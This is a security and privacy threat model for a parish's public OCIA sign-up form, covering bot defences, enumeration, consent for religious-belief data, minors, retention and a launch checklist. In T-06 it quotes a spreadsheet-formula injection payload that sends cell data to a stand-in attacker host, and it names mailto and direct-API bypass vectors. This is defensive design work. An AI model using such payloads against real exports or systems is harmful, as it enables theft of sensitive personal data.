# Public OCIA Sign-Up — Threat Model

**Owner:** security & privacy engineer
**Scope:** the unauthenticated `/inquire` page, its submission endpoint, the `inquiries` table, the
staff review queue, and the notification path.
**Out of scope:** RLS policy text and role grants — owned by `access-control.md`. This document
asserts *preconditions* on that work and does not restate it.
**Assumed decisions:** moderated review queue · new `inquiries` table · no canonical-type
self-selection by the inquirer.

> **Standing assumption:** nothing is protected today. RLS is `FOR ALL USING (true) WITH CHECK (true)`
> with no `TO` clause on all 10 tables (`src/db/setup-rls.ts:30-35`), which grants `PUBLIC` —
> including `anon` — full CRUD. Auth is a localStorage shim with hardcoded passwords
> (`src/lib/auth.tsx:12-40`), so `auth.uid()` is `NULL`. The anon key ships in the client bundle
> (`src/lib/supabase.ts:3-6`). **If an `inquiries` table is created into that environment today, it
> is a public, world-writable, world-readable table of religious-belief data.** See the go/no-go
> checklist (§8). This page must not be publicly reachable before those conditions hold.

---

## 1. Threat table

Likelihood and Impact are `Low / Med / High`. "Where enforced" names the layer that must actually
carry the control — not where it would be nice to have it.

| # | Threat | Likelihood | Impact | Mitigation | Where enforced |
|---|---|---|---|---|---|
| **T-01** | **Bot spam / form flooding.** Commodity form-spam scanners find any public POST within days of it being indexed. Queue fills with garbage; staff stop reading it; a real inquirer is missed. | **High** | Med | Layered stack per §2: honeypot → server-side timing floor → signed single-use form token → per-IP and global rate limit → conditional invisible challenge. Duplicate-email suppression. Global circuit breaker pauses sign-ups automatically. | Server function (submission handler); rate-limit store; platform WAF; parish settings row (`inquiries_open`) |
| **T-02** | **Resource exhaustion.** Unbounded free text bloats the DB; one notification email per submission burns the sending quota and gets the parish domain blacklisted — which then breaks staff password resets; a 50k-row queue kills the ExcelJS export in the staff browser (`src/lib/export.ts:19-73`). | Med | **High** | Hard `CHECK (char_length(col) <= n)` on every text column (DB has **zero** CHECKs today — see backlog DB-6); Zod `.strict()` with `.max()` server-side; request body size cap; **digest** notification (one email per 15 min, never per row); circuit breaker; queue view paginated, export capped. | Postgres constraints; server function; notification job |
| **T-03** | **Email enumeration.** A stranger probes addresses to learn who has inquired about becoming Catholic. In a mixed-faith household or a hostile family this is a safety issue, not a privacy nicety. | Med | **High** | Uniform response for every outcome — new, duplicate, rate-limited, suppressed, blocked — same body, same status, same latency band (fixed floor + jitter). Never "you've already signed up." No public read endpoint. Never return the inserted row (**do not copy** `.select().single()` from `src/hooks/use-walk-in.ts:28-29`). No "check my status" page in v1. | Server function response shaping; absence of any public GET |
| **T-04** | **Joe-jobbing** — submitting a third party's real details. Parish then phones or writes to someone who never asked, potentially outing them. | Med | **High** | Double opt-in: signed, single-use confirmation link to the submitted address; unconfirmed rows land in a separate low-priority bucket, never in the main queue, and auto-expire in 14 days. Confirmation email reveals nothing beyond "this address was entered on St. Michael Parish's OCIA form" + a one-click suppression link. Phone-only inquiries cannot be double opt-in'd — they are marked `unverified` and covered by SOP: first contact is neutral, no voicemail, no physical mail before the person confirms. Never print inquirer names in a bulletin or a shared drive. | Server function; confirmation token; **written staff SOP** (the SOP is the real control here, not code) |
| **T-05** | **Scraping the inquiry queue.** Not the public page — it renders no data. The target is `inquiries` itself, readable by anyone holding the bundled anon key while `src/db/setup-rls.ts:30-35` stands. | **High** (today) | **Critical** | Precondition, not a mitigation: SEC-3 + SEC-4 must land, with `anon` holding **no** SELECT/UPDATE/DELETE on `inquiries`. Policy text is `access-control.md`'s; the *verification* is ours — see §8 item 4. Per-path `robots.txt`: allow `/inquire`, disallow the app (backlog SEC-8 asks for a blanket disallow; that would hide the one page people need — fix it per-path instead of globally, `public/robots.txt:3`). | RLS (peer doc); verified by test with the bundled anon key |
| **T-06** | **Injection into CSV/XLSX export.** A `name` of `=HYPERLINK("http://evil/"&A1,"click")` or `@SUM(...)` executing when a director opens the roster. | Low | Med | Today ExcelJS writes strings as shared strings, so `src/lib/export.ts:44-46` is *incidentally* safe — but the same values flow into any future CSV writer, and staff "Save As CSV" re-arms it. Sanitize once at the boundary: prefix any value starting with `= + - @`, tab, or CR with `'`. Applies to all 10 exporters (`src/lib/export.ts:79,136,174,214,279,306,375,414,453,482`). | `downloadXlsx()` in `src/lib/export.ts` and any future CSV writer |
| **T-07** | **Notification email as spam relay / header injection.** Attacker puts their message in the "what brings you here" field; the parish's mail server delivers it to staff. CRLF in a field used for `Subject:`/`Reply-To:` forges headers. | Med | Med | **The notification carries no submitter content at all.** Body is: *"N new inquiries are waiting. Sign in to review."* No name, no email, no free text, no `Reply-To` derived from the inquiry. This single decision kills relay abuse, header injection, XSS in the mail client, and Art. 9 data sitting in a staff member's personal Gmail. Reject CR/LF in every field server-side regardless. | Notification job; Zod validators |
| **T-08** | **Stored XSS in the admin queue.** Payload in a free-text field executing in a director's authenticated session. | Low | **High** | React escapes by default and the repo has **zero** `dangerouslySetInnerHTML` (verified: no occurrences in `src/`) — preserve that. Residual vectors: (a) `href={\`mailto:${email}\`}` with a `javascript:`/CRLF payload → validate email server-side and build the URL with `encodeURIComponent`; (b) never auto-linkify URLs found in free text; (c) any future markdown renderer must be allowlisted. Add a CSP — there is none today (`netlify.toml:1-7`, no `vercel.json`). | Queue components; response headers |
| **T-09** | **Direct PostgREST bypass.** Attacker skips the React form entirely and POSTs to `/rest/v1/inquiries` with the bundled anon key, bypassing every honeypot, timing check, and rate limit that lives in the browser. | **High** | **High** | Submission **must** go through a TanStack `createServerFn` handler, not the browser anon client. `anon` gets no INSERT grant on `inquiries`. The existing walk-in flow does exactly the wrong thing (`src/hooks/use-walk-in.ts:16-31`) — it inserts straight from the browser; do not use it as a template. Payload is a closed Zod object (`.strict()`); `parish_id`, `status`, `created_at`, `source_hash` are server-derived (the SEC-7 rule). | Server function; RLS grants (peer doc); Zod schema |
| **T-10** | **Art. 9 special-category data collected without a valid lawful basis.** The form's entire purpose is recording religious belief. | **High** (by default) | **High** | §4: explicit consent (Art. 9(2)(a)) + Art. 6(1)(a), unbundled and non-pre-ticked; versioned privacy notice; consent evidence stored as version slug + notice hash + timestamp, never a bare boolean. | Form UI; `inquiries` consent columns; published notice at a stable URL |
| **T-11** | **A minor submits alone.** Confirmation inquirers are routinely 13–17. Nothing in the schema distinguishes them today (backlog PRIV-2). | **High** | **High** | §5: a single "Are you 18 or older?" question; a *guardian-led* branch rather than a block; guardian is the contact of record; guardian gives the consent; `submitted_by_guardian` recorded; no DOB at sign-up. | Form branching; server validation; `inquiries` schema |
| **T-12** | **Retention drift.** Inquiries live forever because no purge job exists. Declined and spam rows accumulate as an ever-growing corpus of Art. 9 data. | **High** | Med | §6 schedule, implemented as a scheduled purge (`pg_cron` or platform cron) that must be *observed deleting a test row* before launch. A retention policy with no job is a policy fiction. | Scheduled job; documented in the privacy notice |
| **T-13** | **Outing via an outbound channel.** A confirmation email arriving in a shared family inbox, or a parish letter to a home address, reveals that someone is exploring conversion. | Med | **High** | Confirmation email subject and body are minimal and non-descriptive of belief. No physical address collected at sign-up (§3). No physical mail until the person has confirmed and chosen a contact preference. Offer "phone only" and "do not leave a voicemail" as first-class options at first contact. | Email templates; staff SOP |
| **T-14** | **Over-broad staff access to the queue.** Every authenticated user can currently do everything; the permissions matrix is inverted (backlog PERM-1) and `readonly` can delete records. | **High** (today) | **High** | Queue is director/coordinator only. Enforcement and policy text belong to `access-control.md`; recorded here as a dependency, and as a go/no-go item. | RLS + server-side authz (peer doc) |
| **T-15** | **The bot defence locks out a legitimate inquirer.** An 80-year-old parishioner on an old iPad fails a challenge and leaves. This is the most likely harm in the whole table and the one nobody logs. | **High** | **High** (pastoral) | No blocking challenge on a first attempt, ever. No image-selection puzzles. Parish phone number printed *above* the submit button, not in a footer. Staff can create an inquiry by hand. Timing check has a **floor only, never a ceiling** — a slow form fill is the signal of a careful human, not a bot. Log challenge-failure counts so the failure is visible. | Form UI; server timing logic; staff-entry path |
| **T-16** | **PII in logs and devtools.** `TanStackDevtools` is mounted **unconditionally** at `src/routes/__root.tsx:159-171` and shipped as a runtime dependency — on a public page it hands every visitor the React Query cache. Platform request logs retain IPs and any field echoed into a URL. | **High** | Med | Gate devtools behind `import.meta.env.DEV` before this page ships. Submission is POST-only — no PII in a query string, ever. Store a salted **hash** of the IP for rate limiting, not the IP. Set a short log-retention window on the platform. | `__root.tsx`; server function; platform config |

---

## 2. Bot mitigation

Constraint: a parish with no budget, no ops rotation, and no one to watch a dashboard. The stack has
to be free, low-maintenance, and fail *open toward the human*.

### Options assessed

| Option | Cost | A11y cost | Privacy cost | Verdict |
|---|---|---|---|---|
| **Honeypot field** | Free | **Zero** if `aria-hidden` + `tabindex="-1"` + `autocomplete="off"` and an unusual name (`parish_fax`, not `email2`) — the failure mode is password-manager autofill, not screen readers | None | **Adopt.** Catches the majority of commodity scanners. |
| **Timing floor (server-side)** | Free | Zero, *if floor-only* | None | **Adopt.** Reject sub-3s submissions. **No upper bound** — an elderly user may take 20 minutes; token TTL (2h) is the only ceiling. |
| **Signed single-use form token** | Free | Zero | None (opaque HMAC, no user identifier) | **Adopt.** Server-issued with the page, HMAC over `(nonce, issued_at)`, single-use. Defeats naive replay against the raw endpoint and makes the timing floor tamper-proof. |
| **Rate limiting** | Free | Zero for humans; shared-NAT collisions are the risk (a parish hall's guest wifi) | Stores a salted IP hash, 30-day TTL | **Adopt.** 3/hour and 10/day per IP hash; global breaker at ~40/hour parish-wide. Tune the per-IP limit generously — a family signing up together from one router must not be blocked. |
| **hCaptcha** | Free tier | **Unacceptable.** Image-selection puzzles are the exact failure the brief names — cognitive load, small targets, timed, poor with screen magnification | Third-party script, IP disclosed to a third country | **Reject as a default.** |
| **Cloudflare Turnstile (managed/invisible)** | Free | Good: no image puzzles; usually invisible, worst case a checkbox. Still a nonzero failure mode for very old browsers | Third-party script; IP + a browser signal to Cloudflare; **must be disclosed in the privacy notice** | **Adopt conditionally** — shown only when L1–L4 signals trip, or globally for 72h during an active flood. Not on by default. |
| **Vercel BotID (basic)** | Free on the linked Vercel project (`.vercel/project.json`) | **Best**: fully invisible, no interaction, no fallback puzzle | First-party to the hosting platform — no *additional* third party beyond the host already processing the request | **Preferred over Turnstile if — and only if — ENG-2 resolves the deploy target to Vercel.** The deploy target is currently ambiguous (three competing configs: `netlify.toml:1-3`, `.vercel/project.json`, a Nitro `.output/`). Resolve ENG-2 first; do not build a control on top of an undecided platform. |
| **Proof-of-work** | Free | **Bad.** Punishes exactly the wrong device — an old Android or a low-end Chromebook. Battery drain, multi-second freeze, no accessible feedback | None | **Reject.** Also ineffective: real spammers have more compute than parishioners do. |

### Recommended layered stack

Ordered by when it runs. Layers 1–5 are invisible and unconditional. Layer 6 fires only on suspicion.

1. **No public read surface.** One POST endpoint. Nothing to enumerate, nothing to scrape.
2. **Honeypot** — silent accept-and-discard on trip (return the normal success page; never tell the bot).
3. **Signed single-use form token** with a **3-second server-side timing floor**, no ceiling.
4. **Rate limit** on salted IP hash: 3/hour, 10/day. Silent, uniform response on trip (T-03).
5. **Duplicate suppression**: same normalized email within 30 days is a no-op returning the identical success page.
6. **Conditional invisible challenge** (BotID on Vercel, else Turnstile managed) — armed only when (a) layers 2–4 have tripped for this IP hash in the last hour, or (b) the global breaker is warm, or (c) staff manually raise the level during an incident.
7. **Global circuit breaker**: >40 inquiries/hour flips `inquiries_open = false`; the page renders "Sign-ups are paused — please call the parish office at ___"; one email to the director. This is the entire monitoring story and it is deliberately enough (§7).

**Non-negotiable escape hatches.** The parish phone number appears above the submit button on every
render. The form works without JavaScript for the core fields, or degrades to the phone number. Any
challenge failure shows a plain-language message naming the phone number — never "Verification
failed. Error 0x0." Staff can create an inquiry by hand from the queue. **A CAPTCHA that blocks an
elderly parishioner is a pastoral failure**: it converts a person reaching out toward the Church into
a person who was turned away by a machine, and nobody will ever know it happened. Budget for that
outcome the way you would budget for a data breach.

---

## 3. Data minimization

The test for every field: **does a staff member need this to decide whether to contact this person,
or to contact them at all?** If the answer is "it'd be useful when we build their record" — that is
review or admission, not sign-up. Every extra field at sign-up is (a) more Art. 9 exposure in a
public-facing table, (b) more abandonment, (c) more to purge, and (d) more to disclose in a breach.

### Recommended minimal public field set

| Field | Required | Cap | Why it must be at sign-up |
|---|---|---|---|
| `first_name` | Yes | 80 | You cannot address a human being without it. |
| `last_name` | Yes | 80 | Disambiguation in the queue; two Marias will happen in year one. |
| `email` | One of email/phone | 254 | The contact channel. Also the double opt-in anchor (T-04). |
| `phone` | One of email/phone | 32 | Many older inquirers have no email. Requiring email alone excludes them. |
| `is_adult` | Yes | — | Binary "Are you 18 or older?" Routes the guardian flow (§5). Cannot be deferred: it changes who consents, on this submission. |
| `baptized` | Yes | enum | `yes` / `no` / `not_sure`. Plain language. This is the one background question that changes what the parish *does next* — and "not sure" must be a first-class, unpenalized answer. Per the agreed decision it does **not** auto-assign a canonical type; it is a routing hint for a human. |
| `message` | No | 1000 | Free text: "Is there anything you'd like us to know?" The pastoral value is high and the cost is one bounded column. Optional, and it must be genuinely optional. |
| `consent` | Yes | — | Unticked checkbox; see §4. |

Guardian branch adds, and only when `is_adult = false`: `guardian_name`, `guardian_email` **or**
`guardian_phone`, `guardian_relationship` (80 chars). The young person's own email is then **not**
collected.

**Server-derived, never accepted from the client** (the SEC-7 rule, `src/lib/server/` pattern):
`id`, `parish_id`, `status` (always `new`), `created_at`, `source_ip_hash`, `consent_version`,
`consent_notice_hash`, `confirmed_at`, `submitted_by_guardian`.

That is 8 visible inputs for an adult. It fits on one phone screen without scrolling. Hold that line.

### Fields peers will ask for — and the answer

| Field | Why it will be requested | Why it is not at sign-up | When to ask |
|---|---|---|---|
| `date_of_birth` (`src/db/schema.ts:146`) | "We need it for the register." | A strong identifier and precise-age data, collected from an anonymous stranger for a record that may be deleted in 14 days. The binary `is_adult` answers the only sign-up question. | Admission — and verify it from the birth certificate the parish already tracks (`src/db/schema.ts:174-176`), not from a text box. |
| `address` / `city` / `state` / `zip` (`:142-145`) | "For mailings and parish-boundary checks." | Home address plus religious interest is the exact combination that enables T-13. There is nothing to mail to a person the parish has not yet spoken to. | Admission. |
| `denomination_of_origin` (`:157`) | "It's how we route candidates." | Art. 9 on its face, and unnecessary: `baptized ∈ {yes,no,not_sure}` gives ~90% of the routing value. Also invites a wrong self-report that then has to be un-taught. | First interview, by a human, with follow-up questions — where DOM-8's validity/doubt distinctions can actually be assessed. |
| `marriage_status` (`:164-172`) | "It determines eligibility." | Genuinely determinative — and genuinely wrong to ask a stranger in a dropdown. "Divorced" in a public Catholic form reads as a gate, and people abandon rather than answer. The current model is also broken (backlog DOM-9/DOM-10): `annulled` is not a marital status, and the case that actually blocks reception is absent — so a sign-up answer would be recorded against a schema that cannot represent the truth. | First interview. Fix DOM-9 first. |
| `participant_type` (catechumen/candidate/…) | "Saves the director a step." | Already decided against, and correctly: inquirers cannot reliably self-classify, and a wrong `catechumen` asserts someone was never baptized (backlog DOM-3). | Assigned by staff at admission. |
| Prior sacraments / certificates | "For the register." | Nothing is registered until admission. | Admission. |
| Sponsor / godparent | "Get them started early." | The parish usually assigns or vets this; asking pre-empts pastoral judgment. | After admission (DOM-14/DOM-15). |
| Spouse or household details | "Context." | Third-party PII collected from someone who cannot consent for them. Never at sign-up. | Only if the person volunteers it in interview. |
| "How did you hear about us?" | Marketing. | Not needed to contact or assess anyone. | Never, or a separate optional survey after admission. |
| Photo / media consent | Bundling. | Bundled consent invalidates the Art. 9 consent it is bundled with (§4). | Separate form, later, separately withdrawable. |
| Language preference | Real pastoral value. | Inferable from the page locale; adding a dropdown to the minimal set costs a field for a signal you already have. | Confirm at first contact. |

**Ask-later list (canonical):** `date_of_birth`, `address`/`city`/`state`/`zip`,
`denomination_of_origin`, `marriage_status`, participant type/track, prior sacraments and
certificates, sponsor/godparent, spouse and household, referral source, photo/media consent,
accessibility needs, language preference.

---

## 4. Special-category data

Under GDPR Art. 9(1), *"data revealing religious or philosophical beliefs"* is special category. A
form headed "Interested in becoming Catholic?" reveals religious belief **from the fact of
submission alone** — before a single question is answered. There is no version of this feature that
avoids Art. 9. Design for it rather than around it.

Territorial note: this is a Washington State parish. GDPR bites only for EU/UK data subjects, and
CCPA/CPRA largely exempts non-profits. Both facts are irrelevant to the design. GDPR is being used as
the ceiling because (a) it is the only regime that treats this data at the sensitivity it actually
has, (b) an EU or UK resident inquiring is entirely plausible, and (c) meeting it costs one checkbox,
three columns, and a published notice. Do not let a jurisdictional argument become a reason to
collect more.

### Lawful basis

- **Art. 6(1)(a) — consent** for the processing generally.
- **Art. 9(2)(a) — explicit consent** as the Art. 9 gateway.

Art. 9(2)(d) — processing by a not-for-profit with a religious aim, relating to *members or persons
in regular contact with it* — is the natural long-term basis and should be used **after admission**.
It is the wrong basis at sign-up: an anonymous inquirer is not yet a member or in regular contact,
and stretching it to cover strangers is exactly the argument that fails on review.

**Document the transition explicitly**, in the notice and in this repo: at admission the basis moves
to Art. 9(2)(d) with Art. 6(1)(b)/(f). This matters because a later withdrawal of consent must not be
read as an obligation to destroy a sacramental record — Art. 17(3)(b) and (d), plus canonical
retention duties, govern there. If the basis shift is not written down before launch, the first
erasure request will be answered by guesswork.

### Explicit consent — what "valid" requires

- **Unticked** checkbox. No pre-selection, no "by submitting you agree."
- **Unbundled.** One consent, for one purpose. Not combined with newsletter, photo, or terms.
- **Specific and informed.** The label states the sensitive nature in plain words, e.g.:
  *"I understand that what I share here shows my interest in the Catholic faith, that this is
  treated as sensitive personal information, and I agree to St. Michael Parish holding it so the
  OCIA team can contact me. I can withdraw this at any time by emailing ______ or calling ______."*
- **Granular where it matters.** A separate, optional checkbox for "you may leave a voicemail /
  write to me at home" — the T-13 control, and it belongs to the person, not the office.
- **As easy to withdraw as to give.** A working link and a working phone number in every email and
  on the confirmation page.
- **Not conditional.** The phone number gets them the same outcome without any of this.

### What the privacy notice must say

Published at a stable, version-slugged URL, linked (not modal-only) from the form, written at roughly
an 8th-grade reading level, one page:

1. **Who the controller is** — the parish's legal entity and its relationship to the archdiocesan
   corporation, with a named contact and a real parish email (not a personal Gmail) and a phone number.
2. **What is collected** — the eight fields, listed literally. No "and similar information."
3. **That it is sensitive** — that answers reveal religious belief and are treated as special-category data.
4. **Why** — to review the inquiry and contact the person about OCIA. Nothing else. No secondary use.
5. **Legal basis** — explicit consent; withdrawable; what happens on withdrawal; that the basis changes at admission.
6. **Who sees it** — named roles (OCIA director, OCIA coordinator), not "our team." Explicitly: not the wider parish, not the bulletin, not volunteers.
7. **Processors** — Supabase (database, US region) and the hosting platform; **and Cloudflare or Vercel if a bot challenge is armed, including that the provider sees their IP address**. Naming the bot-mitigation vendor is not optional.
8. **Retention** — the §6 table, in plain numbers.
9. **Rights** — access, correction, erasure, withdrawal, complaint to a supervisory authority; how to exercise each; a 30-day response commitment.
10. **No automated decision-making** — a human reads every inquiry. State it, because it is true and it is reassuring.
11. **Minors** — the guardian route, in the notice as well as on the form (§5).
12. **Version and date**, matching `consent_version`.

### Recording consent

A boolean is not evidence. Store, server-derived, on every inquiry:

| Column | Content |
|---|---|
| `consent_version` | Slug of the notice in force, e.g. `privacy-notice-2026-08-07` |
| `consent_notice_hash` | SHA-256 of the rendered notice text at submission |
| `consented_at` | Server timestamp |
| `consent_source_hash` | Salted IP hash (the same value the rate limiter uses — not a second copy) |
| `contact_prefs` | The granular voicemail/mail choices |

The notice text is committed to the repo alongside its slug so the hash is reproducible years later.
If the hash of the live notice ever stops matching a stored hash, that consent covered different
words — which is precisely the question a regulator asks.

`marriage_status` and `denomination_of_origin` are excluded from this form (§3). When they are
collected at interview, `denomination_of_origin` remains Art. 9 under the post-admission Art. 9(2)(d)
basis; `marriage_status` is not Art. 9 on its face but is inferentially sensitive in this context and
should carry the same access restrictions.

---

## 5. Minors

Confirmation inquirers are routinely 13–17. The schema cannot represent this today — backlog PRIV-2
exists precisely because nothing distinguishes a minor from an adult across a table holding
addresses, birthdates, and Art. 9 fields. Building a public front door before that flag exists means
minors' data arrives with no marker on it.

**Do we ask?** Yes — one required binary: *"Are you 18 or older?"* Not a date of birth. A DOB is a
strong identifier and precise-age data collected from a stranger; the binary answers the only
question that changes behaviour at sign-up. Real age verification happens at admission from the birth
certificate the parish already tracks (`src/db/schema.ts:174-176`).

**Do we gate?** No — not in the sense of blocking. Refusing a 15-year-old who found the parish page
and worked up the courage to fill it in is a pastoral failure of the same kind as §T-15. The form
**branches** instead.

### The guardian-led branch

When `is_adult = false`, the form reframes rather than refuses:

> *"Great — for anyone under 18 we ask a parent or guardian to fill this in with you. Please have
> them complete the next part, or call the parish office at ______."*

- Contact of record becomes the **guardian**: `guardian_name`, `guardian_email` or `guardian_phone`, `guardian_relationship`.
- The young person's own email is **not collected**.
- The consent checkbox becomes guardian consent, worded as such.
- `submitted_by_guardian = true` and `minor_declared = true` are recorded server-side.
- The double opt-in confirmation goes to the **guardian's** address.

This framing means the parish never collects personal data *directly from a child* — the guardian
enters it — which is the clean posture for COPPA (US, under 13) and removes the need to build a
verifiable-parental-consent mechanism a parish cannot maintain. Under GDPR, Art. 8's 13–16 threshold
governs Art. 6(1)(a) consent for information-society services; for **Art. 9 explicit consent** the
conservative and pastorally correct line is to require guardian consent for everyone under 18. That
is also the simplest rule for a volunteer to apply correctly at 9pm.

We cannot verify guardianship at sign-up, and pretending otherwise would be theatre. The real control
is the staff phone call before any in-person contact — write that into the SOP.

### What changes downstream when a minor submits

- The row is flagged and visually marked in the queue. It is **excluded from every export and every
  notification body by default** (the notification carries no content anyway — T-07).
- Contact goes to the guardian, never directly to the young person, until admission and until parish
  safeguarding policy says otherwise.
- Safeguarding is a parallel obligation, not covered by this document: whoever owns the archdiocesan
  safeguarding policy must confirm the flow before launch, and their name goes in the go/no-go list.
- If PRIV-2's minor flag does not exist on `participants` at admission time, the flag is lost on
  promotion. Land PRIV-2 first or promotion silently drops the marker.

---

## 6. Retention and deletion

| State | Retention | Action at expiry |
|---|---|---|
| Flagged spam / honeypot trip / rate-limit trip | **7 days** | Hard delete. Keep only the salted IP hash + a counter (30 days) for rate limiting. Never keep the payload "in case." |
| Unconfirmed (double opt-in never clicked) | **14 days** | Hard delete. Silently — no reminder chain. |
| Confirmed, awaiting review | Until reviewed, **max 90 days** | Escalate to the director at 30 days; hard delete at 90 with a notice email to the person. |
| Declined, or contacted with no response | **12 months** from last contact | Hard delete. Optionally retain a salted email hash on a suppression list so a repeat joe-job is caught. |
| Withdrawn by the person | **Immediate** | Hard delete + email hash to the suppression list. Hash only. |
| Admitted → promoted to `participants` | **30 days** after promotion | Hard delete the `inquiries` row. The participant record governs from then on; sacramental records follow canonical retention (permanent — note DB-8 proposes soft deletes there; `inquiries` is the opposite case and must hard-delete). |
| Consent evidence | Life of the inquiry **+ 12 months** | Deleted with the row, except where a live complaint requires it. |

**Hard delete means hard delete.** No `deleted_at`, no archive table, no CSV on someone's desktop.
The one thing that survives is an append-only `inquiry_audit` row carrying `(inquiry_id, action,
actor_id, timestamp)` and **no PII** — enough to answer "what happened to that inquiry" without
retaining the inquiry.

**Exercising a deletion request.** Published in the notice and in every email: a named parish email
and a phone number. Any request — email, phone, in person after Mass — is honoured within **30 days**
(GDPR's one month), by any of the following, all of which must exist:

1. A **Delete** action in the queue that genuinely destroys the row.
2. A one-click suppression link in the confirmation email (T-04's control doubling as a self-service erasure).
3. A manual path for a phone request, with the staff member recording the audit row.

Identity check: for a *deletion* request, matching the email or phone on file is proportionate — do
not demand ID for a destructive request the person is entitled to make. For an *access* request,
verify more carefully, since disclosure is the risk.

**The purge job.** Scheduled (Supabase `pg_cron` or a platform cron), idempotent, logged to
`inquiry_audit` in aggregate. It must be deployed and **observed deleting a real test row in
staging** before launch. There is no scheduled-job infrastructure in this repo today; until that
exists, everything in this section is a document, not a control.

---

## 7. Incident posture

**Detection — designed for a parish, meaning nobody is watching.** Every signal below must page a
human by email or take automatic action; none of them may live only on a dashboard.

| Signal | Threshold | Action |
|---|---|---|
| Inquiries/hour | > 40 | **Automatic**: circuit breaker flips `inquiries_open = false`; page shows "Sign-ups paused — please call ______"; one email to the director. |
| Confirmation-click ratio | < 40% over 24h | Email the director; arm the challenge globally for 72h. Bots do not click confirmation links; this is the highest-signal, lowest-noise detector available. |
| Honeypot / timing-floor trips | > 20/hour | Arm the conditional challenge. |
| Submissions from one /24 or ASN | > 60% of an hour's volume | Arm the challenge; consider a platform-level block. |
| Supabase row count / egress | Plan-relative alert | Email. Egress spikes with no matching queue activity mean **someone is reading the table** (T-05). |
| Email bounce / complaint rate | > 5% | Pause notifications before the sending domain is blacklisted and staff password resets break with it. |

**If the queue is flooded.** Breaker trips (automatically). Then: (1) do not bulk-delete blindly —
partition by `confirmed_at`; confirmed rows are probably real people. (2) Hard-delete unconfirmed rows
inside the flood window. (3) Rotate the form-token HMAC secret. (4) Arm the challenge globally for
72h. (5) Re-open and watch the confirmation ratio for 24h. (6) Write down what the attacker's
signature was — it is almost always reusable.

**If the queue is scraped** — i.e. `inquiries` was readable by `anon`. Treat as confirmed
exfiltration of the whole table, because the anon key is in the client bundle and there is no
per-row audit to prove otherwise:

1. Rotate the Supabase anon **and** service-role keys immediately (backlog SEC-1 already requires this).
2. Fix the policy; verify with the *old* client bundle's key that reads now fail.
3. Assume every row is public. Enumerate affected individuals from the audit trail and current table.
4. **This is Art. 9 data. If any affected person is an EU/UK data subject, notification to the
   supervisory authority is required within 72 hours of becoming aware (Art. 33), and notification to
   the individuals is likely required (Art. 34) given the high risk — a list of people exploring
   conversion is materially dangerous in some households.** Say this to the pastor in these words.
5. Notify affected individuals regardless of whether a statute compels it. The parish's obligation
   here is not primarily legal.
6. Preserve platform logs before retention expires them.

**Before launch, written down and posted:** who the breach contact is, who the archdiocesan
safeguarding contact is, who can rotate Supabase keys at 11pm, and the fact that the 72-hour clock
starts at *awareness*, not at *confirmation*.

---

## 8. Go / no-go checklist

Every item is a **hard** condition. This page must not be publicly reachable until all are true and
verified — verified meaning someone ran the check, not that someone believes it.

**Foundations**

1. **REL-1 complete** — git history and a remote exist. You cannot respond to an incident, or prove what shipped, on an untracked working tree.
2. **SEC-1 complete** — anon and service-role keys rotated; deployment protection settled; **ENG-2 resolved** so exactly one production surface exists (`netlify.toml:1-3` vs `.vercel/project.json` vs `.output/` is currently unresolved — a bot control cannot be built on an undecided platform).
3. **SEC-3 complete** — real Supabase Auth. The admin queue is unauthenticated today (`src/lib/auth.tsx:12-40`) and `auth.uid()` is `NULL`, so no correct RLS policy can pass.

**Access (policies owned by `access-control.md`; these are the verifications we require)**

4. **Verified by test**, using the anon key extracted from the production client bundle: `select * from inquiries` returns an error or zero rows. Also verified for `update` and `delete`. The dev-wide policy at `src/db/setup-rls.ts:30-35` is gone.
5. **Verified by test**: a direct PostgREST `POST /rest/v1/inquiries` with the anon key is rejected. `anon` holds no INSERT grant. Submission flows only through a `createServerFn` handler — **not** the browser pattern at `src/hooks/use-walk-in.ts:16-31`.
6. **PERM-1 addressed for this surface**: only director and coordinator can read the queue.

**Submission path**

7. Payload is a `.strict()` Zod object with `.max()` on every string. `parish_id`, `status`, `created_at`, `source_ip_hash`, and all consent columns are server-derived (SEC-7 rule). CR/LF rejected in every field.
8. `CHECK (char_length(...) <= n)` on every text column in `inquiries`, plus a request body size cap. (The DB has zero CHECKs today — backlog DB-6.)
9. Rate limiting live and load-tested. Global circuit breaker live and **manually triggered once in staging**, with the paused-state page and the director email both observed.
10. Honeypot, timing floor (floor only), and signed single-use token all live. Conditional challenge configured but **off by default**.

**Privacy**

11. Privacy notice published at a stable version-slugged URL; `consent_version` + `consent_notice_hash` stored per row; consent checkbox unticked, unbundled, and separately withdrawable.
12. Retention purge job deployed and **observed deleting a test row**. Delete action in the queue performs a hard delete.
13. Minor path implemented (guardian branch, no DOB collected, `minor_declared` + `submitted_by_guardian` recorded) and **PRIV-2's minor flag exists on `participants`**, so the marker survives promotion.
14. Double opt-in live; confirmation email is content-free and carries a working one-click suppression link.

**Downstream surfaces**

15. Notification email contains **no** submitter-supplied content and no `Reply-To` derived from the inquiry — verified by submitting a test payload containing an XSS string and a CRLF header and reading the delivered mail.
16. Export sanitizer for leading `= + - @` / tab / CR in `src/lib/export.ts`, covering all 10 exporters.
17. Zero `dangerouslySetInnerHTML` in the queue UI; `mailto:` built with `encodeURIComponent` over a server-validated address; no auto-linkification of free text.
18. **`TanStackDevtools` gated behind `import.meta.env.DEV`** — currently mounted unconditionally at `src/routes/__root.tsx:159-171`, which would expose the React Query cache to every visitor of a public page.
19. CSP and security headers set on the public route (none exist today). `public/robots.txt` allows `/inquire` and disallows the application — per-path, not the blanket disallow SEC-8 describes.

**People**

20. A named parish data contact with a parish email address (not a personal Gmail), who knows the 72-hour awareness clock.
21. Archdiocesan safeguarding contact identified and the minor flow reviewed by them.
22. Staff SOP written and read: neutral first contact, no voicemail or physical mail before confirmation, no inquirer names in the bulletin or a shared drive, manual-entry path for anyone the bot defences turn away.
23. The parish office phone number is on the form, above the submit button.

---

## Open questions for the peer designing `access-control.md`

- Does `inquiries` sit in `public` with an explicit `anon` deny, or in a separate schema not exposed by PostgREST? The latter is stronger and removes an entire class of misconfiguration.
- Which role does the submission server function assume — service-role (RLS-bypassing, and therefore the entire control surface) or a dedicated `inquiry_writer` with INSERT-only on one table? Strongly prefer the latter; service-role for a public endpoint is a single mistake away from full database access.
- Does the promotion path (inquiry → `participants`) run in a transaction that deletes the source row, and who is authorized to invoke it?
